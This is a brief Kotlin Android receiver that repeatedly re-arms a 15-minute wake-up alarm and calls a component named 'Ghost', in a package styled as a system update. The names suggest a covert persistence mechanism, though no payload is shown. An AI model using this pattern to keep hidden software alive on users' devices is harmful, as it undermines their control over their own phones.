package com.sys.upd

import android.app.AlarmManager
import android.app.PendingIntent
import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.os.Build

class Boot : BroadcastReceiver() {
    companion object {
        private const val REQ = 7
        private const val INTERVAL = 15 * 60_000L

        fun arm(c: Context) {
            if (!Cfg.ready(c)) return
            val am = c.getSystemService(Context.ALARM_SERVICE) as AlarmManager
            val pi = PendingIntent.getBroadcast(c, REQ,
                Intent(c, Boot::class.java).setAction("arm"),
                PendingIntent.FLAG_IMMUTABLE or PendingIntent.FLAG_UPDATE_CURRENT)
            val at = System.currentTimeMillis() + INTERVAL
            val exact = Build.VERSION.SDK_INT < 31 || am.canScheduleExactAlarms()
            runCatching {
                if (exact) am.setExactAndAllowWhileIdle(AlarmManager.RTC_WAKEUP, at, pi)
                else am.setAndAllowWhileIdle(AlarmManager.RTC_WAKEUP, at, pi)
            }
        }
    }

    override fun onReceive(c: Context, i: Intent) {
        if (Cfg.ready(c)) Ghost.up(c)
        arm(c)
    }
}
